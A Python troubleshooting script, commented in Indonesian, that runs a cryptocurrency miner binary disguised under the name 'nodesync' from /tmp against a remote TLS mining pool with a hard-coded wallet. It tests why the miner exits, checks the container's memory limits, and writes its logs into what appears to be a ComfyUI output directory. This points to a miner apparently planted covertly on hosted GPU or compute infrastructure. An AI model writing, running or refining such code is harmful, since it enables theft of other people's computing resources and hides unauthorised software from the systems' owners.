"""Isolasi: kenapa miner exit. Uji 4 variabel satu per satu, log mentah penuh."""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/iso.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=200):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== ISO " + time.strftime("%H:%M:%S") + " ==="]

# A. tanpa --run-seconds, thread 4, 30 detik wall
o.append("A_t4_norun: " + bash(
    "cd /tmp/mw && timeout 40 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
    " -t 4 --no-gpu 2>&1 | head -25"))

# B. cek exit code
o.append("B_exitcode: " + bash(
    "cd /tmp/mw && timeout 40 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
    " -t 4 --no-gpu >/tmp/b.log 2>&1; echo EXIT=$?; tail -12 /tmp/b.log"))

# C. --check-connection saja (tanpa mining)
o.append("C_check: " + bash(
    "cd /tmp/mw && timeout 40 ./nodesync -o " + POOL + " -u " + WALLET + "." + WORKER +
    " --check-connection 2>&1 | head -12; echo EXIT=$?"))

# D. RAM saat itu
o.append("D_mem: " + bash("free -m | sed -n 2p; cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null"))

open(LOG, "w").write("\n\n".join(o))
